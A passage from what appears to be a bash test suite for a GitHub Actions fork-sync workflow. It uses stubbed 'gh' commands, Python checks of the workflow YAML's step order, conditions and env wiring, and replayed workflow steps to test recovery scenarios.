OUTPUT="$(cd "${EMPTY_DIR}" && env -i PATH="${PATH}" HOME="${CASE_DIR}/home" GIT_CONFIG_GLOBAL=/dev/null \
  GIT_CONFIG_NOSYSTEM=1 GIT_CEILING_DIRECTORIES="${TMP_ROOT}" bash "${STATUS_SCRIPT}" 2>&1)"
RC=$?
check "status: outside a git repo, no env at all, exits 0 with warnings" "rc=${RC}: ${OUTPUT}" \
  bash -c '[ "$1" -eq 0 ] && grep -q "GITHUB_OUTPUT is not set" <<<"$2" && grep -q "GITHUB_STEP_SUMMARY is not set" <<<"$2"' \
  _ "${RC}" "${OUTPUT}"

run_script "${STATUS_SCRIPT}" -- DEFAULT_BRANCH=main GITHUB_OUTPUT="${CASE_DIR}" GITHUB_STEP_SUMMARY="${CASE_DIR}" JOB_STATUS=success
check "status: unwritable GITHUB_OUTPUT/GITHUB_STEP_SUMMARY exits 0 with warnings" "rc=${RC}: ${OUTPUT}" \
  bash -c '[ "$1" -eq 0 ] && grep -q "could not write step outputs" <<<"$2" && grep -q "could not write the job summary" <<<"$2"' \
  _ "${RC}" "${OUTPUT}"

# ---- create-sync-pr.sh: compare link ----

# gh stub for create-sync-pr.sh: `pr list` prints nothing (no open PR); `pr create`
# copies its --body-file to GH_STUB_BODY and prints a PR URL.
PR_STUB_BIN="${TMP_ROOT}/bin-pr"
mkdir -p "${PR_STUB_BIN}"
cat > "${PR_STUB_BIN}/gh" <<'STUB'
#!/usr/bin/env bash
if [ "$1 $2" = "pr create" ]; then
  while [ "$#" -gt 0 ]; do
    if [ "$1" = "--body-file" ]; then cp "$2" "${GH_STUB_BODY}"; fi
    shift
  done
  echo "https://github.com/acme-org/widget-fork/pull/77"
fi
STUB
chmod +x "${PR_STUB_BIN}/gh"

create_pr() {
  # create_pr <current_sha> <upstream_sha>
  : > "${OUT_FILE}"
  : > "${CASE_DIR}/pr_body.md"
  mkdir -p "${CASE_DIR}/runner_temp"
  run_script "${CREATE_PR_SCRIPT}" -- PATH="${PR_STUB_BIN}:${PATH}" GH_TOKEN=dummy REPO=acme-org/widget-fork \
    DEFAULT_BRANCH=main UPSTREAM_OWNER=acme UPSTREAM_REPO=widget DIFF_STATS="1 file changed" \
    SECURITY_FILES="None detected" HAS_SECURITY_CHANGES=false CURRENT_SHA="$1" UPSTREAM_SHA="$2" \
    GITHUB_OUTPUT="${OUT_FILE}" RUNNER_TEMP="${CASE_DIR}/runner_temp" GH_STUB_BODY="${CASE_DIR}/pr_body.md"
}

build_line_repo
create_pr "${C1}" "${C4}"
check "create-pr: distinct SHAs -> compare link present" "rc=${RC}: ${OUTPUT}; body: $(tr '\n' '|' < "${CASE_DIR}/pr_body.md")" \
  bash -c '[ "$1" -eq 0 ] && grep -qF "### Upstream Comparison" "$2" && grep -qF "https://github.com/acme/widget/compare/$3...$4" "$2"' \
  _ "${RC}" "${CASE_DIR}/pr_body.md" "${C1}" "${C4}"
assert_outputs "create-pr: outputs pr_created/pr_number" pr_created=true pr_number=77
# The merge-commit instruction must sit at the top of the body (before the diff
# stats) and also be a checklist item.
MERGE_LINE='> **Merge this PR with "Create a merge commit".** Squash or rebase merges'
check "create-pr: body opens with the merge-commit instruction" "body: $(head -n 5 "${CASE_DIR}/pr_body.md" | tr '\n' '|')" \
  bash -c 'line=$(grep -nF -- "$2" "$1" | head -n 1 | cut -d: -f1); diff=$(grep -nF "### Diff Stats" "$1" | cut -d: -f1);
    [ -n "${line}" ] && [ "${line}" -le 3 ] && [ "${line}" -lt "${diff}" ] && grep -qF "break tracking for the next sync" "$1"' \
  _ "${CASE_DIR}/pr_body.md" "${MERGE_LINE}"
check "create-pr: checklist has the merge-commit item" "body: $(tr '\n' '|' < "${CASE_DIR}/pr_body.md")" \
  grep -qxF -- '- [ ] Merge with **"Create a merge commit"** (not squash or rebase)' "${CASE_DIR}/pr_body.md"
check "create-pr: body file goes to RUNNER_TEMP, not a fixed /tmp path" "runner_temp: $(ls "${CASE_DIR}/runner_temp")" \
  bash -c 'ls "$1" | grep -q "^pr_body\."' _ "${CASE_DIR}/runner_temp"
for args in "${C4} ${C4}|equal SHAs" " ${C4}|empty CURRENT_SHA" "${C4} |empty UPSTREAM_SHA" "${C1^^} ${C4}|invalid CURRENT_SHA"; do
  shas="${args%%|*}"
  label="${args#*|}"
  cur="${shas%% *}"
  up="${shas#* }"
  create_pr "${cur}" "${up}"
  check "create-pr: ${label} -> compare link omitted, PR still created" \
    "rc=${RC}: ${OUTPUT}; body: $(tr '\n' '|' < "${CASE_DIR}/pr_body.md")" \
    bash -c '[ "$1" -eq 0 ] && [ -s "$2" ] && ! grep -qF "Upstream Comparison" "$2" && ! grep -qF "/compare/" "$2" && grep -qF "### Review Checklist" "$2" && grep -qF "Create a merge commit" "$2"' \
    _ "${RC}" "${CASE_DIR}/pr_body.md"
done

# ======================= 4. workflow wiring =======================

WIRING_OUT="$(python3 -I - "${SYNC_WORKFLOW}" "${REPO_ROOT}" <<'PY' 2>&1
import pathlib, re, sys, yaml

wf_path, root = sys.argv[1], pathlib.Path(sys.argv[2])
wf = yaml.safe_load(open(wf_path))
job = wf["jobs"]["sync"]
steps = job["steps"]
results = []

def check(name, ok, detail=""):
    results.append((name, bool(ok), detail))

names = [s.get("name") for s in steps]
expected_order = [
    "Checkout fork",
    "Verify reusable workflow identity",
    "Checkout shared-workflows scripts",
    "Add upstream remote",
    "Fetch upstream default branch",
    "Verify upstream repo identity",
    "Compare SHAs",
    "Check sync baseline (pre-merge)",
    "Exit early if in sync",
    "Attempt fast-forward merge",
    "Fail workflow on divergence",
    "Check sync baseline (post-merge)",
    "Push upstream-tracking",
    "Check whether a sync PR is needed",
    "Generate diff stats",
    "Check for security-relevant changes",
    "Create pull request",
    "Collect sync status",
    "Update sync-stalled issue",
]
check("wiring: steps are in the expected order", names == expected_order, f"got {names}")

by_name = {s.get("name"): s for s in steps}
for gone in ("Open divergence issue on merge failure", "Update FORK_MANIFEST.json", "Commit manifest update"):
    check(f"wiring: step '{gone}' removed", gone not in by_name)
check("wiring: 'Fail workflow on divergence' kept",
      by_name.get("Fail workflow on divergence", {}).get("if")
      == "steps.compare.outputs.in_sync == 'false' && steps.merge.outputs.merge_success == 'false'")
for gone in ("scripts/sync-upstream/update-fork-manifest.sh", "scripts/sync-upstream/create-divergence-issue.js"):
    check(f"wiring: {gone} deleted", not (root / gone).exists())
text = open(wf_path).read()
check("wiring: workflow never writes or commits FORK_MANIFEST.json",
      not re.search(r"git (add|commit)|update-fork-manifest|create-divergence-issue|last_synced", text))

ALWAYS = ("always() && steps.workflow-identity.outcome == 'success' "
          "&& steps.shared-scripts.outcome == 'success'")
NEEDS_PR = "steps.needs-pr.outputs.needs_pr == 'true'"
expected = {
    "Verify reusable workflow identity": ("workflow-identity", None),
    "Fetch upstream default branch": ("fetch", None),
    "Checkout shared-workflows scripts": ("shared-scripts", None),
    "Verify upstream repo identity": ("identity", None),
    "Compare SHAs": ("compare", None),
    "Check sync baseline (pre-merge)": ("baseline-pre", None),
    "Attempt fast-forward merge": ("merge", "steps.compare.outputs.in_sync == 'false'"),
    "Check sync baseline (post-merge)": ("baseline-post",
        "steps.merge.outputs.merge_success == 'true' || steps.compare.outputs.in_sync == 'true'"),
    "Push upstream-tracking": ("push",
        "steps.compare.outputs.in_sync == 'false' && steps.merge.outputs.merge_success == 'true'"),
    "Check whether a sync PR is needed": ("needs-pr",
        "steps.push.outcome == 'success' || steps.compare.outputs.in_sync == 'true'"),
    "Generate diff stats": ("diff", NEEDS_PR),
    "Check for security-relevant changes": ("security", NEEDS_PR),
    "Create pull request": ("create-pr", NEEDS_PR),
    "Collect sync status": ("status", ALWAYS),
    "Update sync-stalled issue": ("stall-issue", ALWAYS),
}
for name, (sid, cond) in expected.items():
    s = by_name.get(name, {})
    check(f"wiring: '{name}' has id '{sid}'", s.get("id") == sid, f"id={s.get('id')!r}")
    check(f"wiring: '{name}' if: {cond}", s.get("if") == cond, f"if={s.get('if')!r}")

check("wiring: baseline pre runs check-baseline.sh pre",
      by_name["Check sync baseline (pre-merge)"].get("run", "").strip()
      == ".shared-workflows/scripts/sync-upstream/check-baseline.sh pre")
check("wiring: baseline post runs check-baseline.sh post",
      by_name["Check sync baseline (post-merge)"].get("run", "").strip()
      == ".shared-workflows/scripts/sync-upstream/check-baseline.sh post")
check("wiring: status step has continue-on-error: true",
      by_name["Collect sync status"].get("continue-on-error") is True)
check("wiring: sync-stalled issue is the last step, status right before it",
      names[-1] == "Update sync-stalled issue" and names[-2] == "Collect sync status")
check("wiring: job outputs include needs_pr",
      job.get("outputs", {}).get("needs_pr") == "${{ steps.needs-pr.outputs.needs_pr }}")

issue = by_name["Update sync-stalled issue"]
pins = set()
for wf_file in (root / ".github" / "workflows").glob("*.yml"):
    pins.update(re.findall(r"actions/github-script@([0-9a-f]{40})", wf_file.read_text()))
check("wiring: issue step uses the pinned actions/github-script SHA used elsewhere",
      issue.get("uses", "").split(" ")[0] == "actions/github-script@f28e40c7f34bde8b3046d885e986cb6290c5673b"
      and pins == {"f28e40c7f34bde8b3046d885e986cb6290c5673b"}, f"uses={issue.get('uses')!r}, pins={pins}")
script_text = issue.get("with", {}).get("script", "")
check("wiring: issue step requires the trusted sync-stalled-issue.js",
      "require('./.shared-workflows/scripts/sync-upstream/sync-stalled-issue.js')" in script_text
      and "core" in script_text)

bad_runs = [s.get("name") for s in steps if "${{" in str(s.get("run", ""))]
check("wiring: no run: block contains ${{", not bad_runs, f"offenders: {bad_runs}")
check("wiring: github-script script: contains no ${{", "${{" not in script_text)

# Every steps.<id>.(outputs.<key>|outcome) reference points at an earlier step,
# and every referenced output is written by that step's run text or script.
ids = [s.get("id") for s in steps]
def step_source(s):
    run = s.get("run", "")
    m = re.search(r"\.shared-workflows/(scripts/\S+)", run)
    return (root / m.group(1)).read_text() if m else run
ref_re = re.compile(r"steps\.([A-Za-z0-9_-]+)\.(outputs\.([A-Za-z0-9_]+)|outcome|conclusion)")
for idx, s in enumerate(steps):
    blobs = [str(s.get("if", ""))] + [str(v) for v in (s.get("env") or {}).values()]
    for blob in blobs:
        for m in ref_re.finditer(blob):
            sid, out = m.group(1), m.group(3)
            if sid not in ids or ids.index(sid) >= idx:
                check(f"wiring: '{s.get('name')}' references earlier step '{sid}'", False, blob)
                continue
            if out:
                src = step_source(steps[ids.index(sid)])
                check(f"wiring: '{s.get('name')}' -> steps.{sid}.outputs.{out} is written",
                      re.search(rf"\b{re.escape(out)}(=|<<)", src), f"not found in step '{sid}' source")

# Env coverage for the new/changed script steps: every env var the script reads
# (not assigned locally, not runner-provided) must be in the step's env.
RUNNER = {"GITHUB_OUTPUT", "GITHUB_STEP_SUMMARY", "RUNNER_TEMP", "PATH", "HOME"}
OPTIONAL = {"VERIFY_RETRY_DELAY"}
def bash_needs(src):
    code = "\n".join(l for l in src.splitlines() if not l.lstrip().startswith("#"))
    refs = set(re.findall(r"\$\{?([A-Z][A-Z0-9_]*)", code))
    assigned = set()
    for m in re.finditer(r"(?<![\w${.-])([A-Z][A-Z0-9_]*)=(?!=)(\S*)", code):
        if not m.group(2).lstrip('"').startswith("${" + m.group(1) + ":-"):
            assigned.add(m.group(1))
    assigned |= set(re.findall(r"\bfor ([A-Z][A-Z0-9_]*) in", code))
    return refs - assigned - RUNNER - OPTIONAL
for name in ("Verify upstream repo identity", "Check sync baseline (pre-merge)",
             "Check sync baseline (post-merge)", "Check whether a sync PR is needed",
             "Collect sync status", "Create pull request"):
    s = by_name[name]
    need = bash_needs(step_source(s))
    have = set((s.get("env") or {}).keys())
    check(f"wiring: '{name}' env provides {sorted(need)}", need <= have, f"missing {sorted(need - have)}")
check("wiring: identity step provides GH_TOKEN", "GH_TOKEN" in (by_name["Verify upstream repo identity"].get("env") or {}))
js = (root / "scripts/sync-upstream/sync-stalled-issue.js").read_text()
js_need = set(re.findall(r"\benv\.([A-Z][A-Z0-9_]*)", js))
issue_env = set((issue.get("env") or {}).keys())
check(f"wiring: issue step env provides {sorted(js_need)}", js_need and js_need <= issue_env,
      f"missing {sorted(js_need - issue_env)}")
status_env = by_name["Collect sync status"].get("env") or {}
check("wiring: status step gets job.status and step outcomes",
      status_env.get("JOB_STATUS") == "${{ job.status }}"
      and status_env.get("FETCH_OUTCOME") == "${{ steps.fetch.outcome }}"
      and status_env.get("PUSH_OUTCOME") == "${{ steps.push.outcome }}"
      and status_env.get("MERGE_SUCCESS") == "${{ steps.merge.outputs.merge_success }}")
check("wiring: issue step gets needs_pr and the PR number",
      issue.get("env", {}).get("NEEDS_PR") == "${{ steps.needs-pr.outputs.needs_pr }}"
      and issue.get("env", {}).get("PR_NUMBER") == "${{ steps.create-pr.outputs.pr_number }}")
npr_env = by_name["Check whether a sync PR is needed"].get("env") or {}
check("wiring: needs-pr step gets GH_TOKEN and REPO",
      npr_env.get("GH_TOKEN") == "${{ github.token }}" and npr_env.get("REPO") == "${{ github.repository }}",
      f"env={npr_env}")
check("wiring: status step gets the needs-pr results",
      status_env.get("NEEDS_PR") == "${{ steps.needs-pr.outputs.needs_pr }}"
      and status_env.get("MERGED_PR") == "${{ steps.needs-pr.outputs.merged_pr }}"
      and status_env.get("NEEDS_PR_TRACKING_SHA") == "${{ steps.needs-pr.outputs.tracking_sha }}")
for sid in ("baseline-pre", "baseline-post"):
    env = next(s for s in steps if s.get("id") == sid).get("env") or {}
    check(f"wiring: {sid} gets BASELINE_SHA from the identity step and a fully-qualified TRACKING_REF",
          env.get("BASELINE_SHA") == "${{ steps.identity.outputs.baseline_sha }}"
          and env.get("TRACKING_REF") == "refs/heads/upstream-tracking")

for name, ok, detail in results:
    print(("PASS" if ok else "FAIL") + "\t" + name + "\t" + detail)
PY
)"
WIRING_RC=$?
check "wiring: YAML parsed and checks ran" "rc=${WIRING_RC}: ${WIRING_OUT}" \
  bash -c '[ "$1" -eq 0 ] && grep -q "^PASS" <<<"$2"' _ "${WIRING_RC}" "${WIRING_OUT}"
while IFS=$'\t' read -r verdict name detail; do
  [ -n "${verdict}" ] || continue
  case "${verdict}" in
    PASS) record "${name}" 0 "" ;;
    FAIL) record "${name}" 1 "${detail}" ;;
  esac
done <<< "${WIRING_OUT}"

# ======== 5. run-based: pushed last run, PR never opened (recovery) ========

STEP_DIR="${TMP_ROOT}/steps"
mkdir -p "${STEP_DIR}"
if python3 -I - "${SYNC_WORKFLOW}" "${STEP_DIR}" <<'PY'
import sys, yaml, pathlib
wf = yaml.safe_load(open(sys.argv[1]))
out = pathlib.Path(sys.argv[2])
wanted = {
    "Compare SHAs": "compare.sh",
    "Check sync baseline (pre-merge)": "baseline_pre.sh",
    "Check sync baseline (post-merge)": "baseline_post.sh",
    "Check whether a sync PR is needed": "needs_pr.sh",
    "Collect sync status": "status.sh",
}
steps = {s.get("name"): s for s in wf["jobs"]["sync"]["steps"]}
for name, fname in wanted.items():
    (out / fname).write_text(steps[name]["run"])
PY
then
  record "extract compare/baseline/needs-pr/status run steps from sync-upstream.yml" 0 ""
else
  record "extract compare/baseline/needs-pr/status run steps from sync-upstream.yml" 1 "python3/yaml extraction failed"
fi

# run_step <name> [VAR=value]...: runs the extracted step like Actions' default bash shell
# (bash --noprofile --norc -eo pipefail {0}).
run_step() {
  local step="$1"
  shift
  (cd "${R}" && env -i PATH="${PATH}" HOME="${CASE_DIR}/home" GIT_CONFIG_GLOBAL=/dev/null GIT_CONFIG_NOSYSTEM=1 \
    GITHUB_OUTPUT="${OUT_FILE}" GITHUB_STEP_SUMMARY="${SUMMARY_FILE}" \
    "$@" bash --noprofile --norc -eo pipefail "${STEP_DIR}/${step}.sh") > "${CASE_DIR}/${step}.log" 2>&1
}

# Previous run fast-forwarded and pushed upstream-tracking to C4 but failed before
# the PR. This run: already in sync, default branch M lacks C4, no PR yet.
build_line_repo
set_tracking "${C4}"
ln -s "${REPO_ROOT}" "${R}/.shared-workflows"
run_step compare DEFAULT_BRANCH=main FORCE=false
check "recovery: compare reports in_sync=true" "in_sync=$(output_value in_sync): $(cat "${CASE_DIR}/compare.log")" \
  [ "$(output_value in_sync)" = "true" ]
run_step baseline_pre BASELINE_SHA="${C1}" TRACKING_REF=refs/heads/upstream-tracking
RC=$?
check "recovery: baseline pre step passes" "rc=${RC}: $(cat "${CASE_DIR}/baseline_pre.log")" [ "${RC}" -eq 0 ]
run_step baseline_post BASELINE_SHA="${C1}" TRACKING_REF=refs/heads/upstream-tracking
RC=$?
check "recovery: baseline post step runs and passes when in sync" "rc=${RC}: $(cat "${CASE_DIR}/baseline_post.log")" [ "${RC}" -eq 0 ]
run_step needs_pr DEFAULT_BRANCH=main TRACKING_REF=refs/heads/upstream-tracking
RC=$?
check "recovery: needs-pr step reports needs_pr=true so the PR steps run" \
  "rc=${RC}, needs_pr=$(output_value needs_pr): $(cat "${CASE_DIR}/needs_pr.log")" \
  bash -c '[ "$1" -eq 0 ] && [ "$2" = "true" ]' _ "${RC}" "$(output_value needs_pr)"
run_step status DEFAULT_BRANCH=main JOB_STATUS=success PUSH_OUTCOME=skipped PR_NUMBER=
RC=$?
check "recovery: status step reports caught up but awaiting review" \
  "rc=${RC}, GITHUB_OUTPUT: $(tr '\n' '|' < "${OUT_FILE}")" \
  bash -c '[ "$1" -eq 0 ] && grep -qx "merged=false" "$2" && grep -qx "commits_behind=0" "$2" && grep -qx "reason=" "$2"' \
  _ "${RC}" "${OUT_FILE}"

# Rebase-merged sync PR, already in sync: needs_pr=false (no re-opened PR), the
# summary says merged, and the stall issue closes.
build_line_repo
rebase_merge "${C2}" "${C3}" "${C4}"
set_tracking "${C4}"
ln -s "${REPO_ROOT}" "${R}/.shared-workflows"
set_prs "$(pr 3 "${C2}")" "$(pr 12 "${C4}")"
run_step compare DEFAULT_BRANCH=main FORCE=false
check "rebase recovery: compare reports in_sync=true" "in_sync=$(output_value in_sync)" [ "$(output_value in_sync)" = "true" ]
run_step baseline_post BASELINE_SHA="${C1}" TRACKING_REF=refs/heads/upstream-tracking
RC=$?
check "rebase recovery: baseline post passes" "rc=${RC}: $(cat "${CASE_DIR}/baseline_post.log")" [ "${RC}" -eq 0 ]
run_step needs_pr DEFAULT_BRANCH=main TRACKING_REF=refs/heads/upstream-tracking PATH="${STUB_BIN}:${PATH}" \
  GH_TOKEN=dummy REPO=acme-org/widget-fork GH_STUB_JSON="${CASE_DIR}/gh_prs.json"
RC=$?
check "rebase recovery: needs-pr step reports needs_pr=false, merged_pr=12 (PR steps skipped)" \
  "rc=${RC}, GITHUB_OUTPUT: $(tr '\n' '|' < "${OUT_FILE}"), log: $(cat "${CASE_DIR}/needs_pr.log")" \
  bash -c '[ "$1" -eq 0 ] && grep -qx needs_pr=false "$2" && grep -qx merged_pr=12 "$2"' _ "${RC}" "${OUT_FILE}"
NPR_NEEDS="$(output_value needs_pr)"
NPR_MERGED="$(output_value merged_pr)"
NPR_SHA="$(output_value tracking_sha)"
: > "${OUT_FILE}"
run_step status DEFAULT_BRANCH=main JOB_STATUS=success PUSH_OUTCOME=skipped PR_NUMBER= \
  NEEDS_PR="${NPR_NEEDS}" MERGED_PR="${NPR_MERGED}" NEEDS_PR_TRACKING_SHA="${NPR_SHA}"
RC=$?
check "rebase recovery: status reports merged via PR #12, caught up" \
  "rc=${RC}, GITHUB_OUTPUT: $(tr '\n' '|' < "${OUT_FILE}")" \
  bash -c '[ "$1" -eq 0 ] && grep -qx merged=true "$2" && grep -qx merged_pr=12 "$2" && grep -qx commits_behind=0 "$2" && grep -qx reason= "$2" && grep -qF "Merged into \`main\` (PR #12)" "$3"' \
  _ "${RC}" "${OUT_FILE}" "${SUMMARY_FILE}"
CLOSE_HARNESS="${TMP_ROOT}/close_harness.js"
cat > "${CLOSE_HARNESS}" <<'JS'
// Runs sync-stalled-issue.js with a mock client holding one open stall issue; prints the result.
const script = require(process.argv[2]);
const calls = [];
const rec = (n) => async (a) => { calls.push({ n, a }); return { data: n === 'listForRepo'
  ? [{ number: 7, title: script.TITLE, user: { login: 'github-actions[bot]', type: 'Bot' },
      body: '<!-- sync-stalled-reason: push -->' }] : {} }; };
const github = { rest: { issues: { listForRepo: rec('listForRepo'), create: rec('create'),
  update: rec('update'), createComment: rec('createComment'), getLabel: rec('getLabel'),
  createLabel: rec('createLabel') } } };
const core = { info() {}, warning() {}, error() {} };
script({ github, context: { repo: { owner: 'acme-org', repo: 'widget-fork' } }, core })
  .then((r) => { console.log(JSON.stringify({ action: r.action,
    closed: calls.some((c) => c.n === 'update' && c.a.state === 'closed'),
    created: calls.some((c) => c.n === 'create') })); })
  .catch((e) => { console.log('ERROR ' + e.message); process.exit(1); });
JS
CLOSE_OUT="$(env -i PATH="${PATH}" JOB_STATUS=success SYNC_REASON="$(output_value reason)" \
  TRACKING_SHA="$(output_value tracking_sha)" UPSTREAM_SHA="$(output_value upstream_sha)" \
  COMMITS_BEHIND="$(output_value commits_behind)" NEEDS_PR="${NPR_NEEDS}" PR_NUMBER= \
  RUN_URL=https://github.com/acme-org/widget-fork/actions/runs/9 \
  node "${CLOSE_HARNESS}" "${REPO_ROOT}/scripts/sync-upstream/sync-stalled-issue.js" 2>&1)"
check "rebase recovery: stall issue closes (needs_pr=false, caught up)" "harness: ${CLOSE_OUT}" \
  [ "${CLOSE_OUT}" = '{"action":"closed","closed":true,"created":false}' ]

# Baseline post step fails the job when upstream-tracking is rewound behind the baseline.
: > "${OUT_FILE}"
set_tracking "${C2}"
run_step baseline_post BASELINE_SHA="${C3}" TRACKING_REF=refs/heads/upstream-tracking
RC=$?
check "baseline post step fails when the baseline is not an ancestor" \
  "rc=${RC}: $(cat "${CASE_DIR}/baseline_post.log")" \
  bash -c '[ "$1" -ne 0 ] && grep -q "::error::Sync baseline" "$2"' _ "${RC}" "${CASE_DIR}/baseline_post.log"

echo
echo "Summary: ${PASS_COUNT} passed, ${FAIL_COUNT} failed"
[ "${FAIL_COUNT}" -eq 0 ]
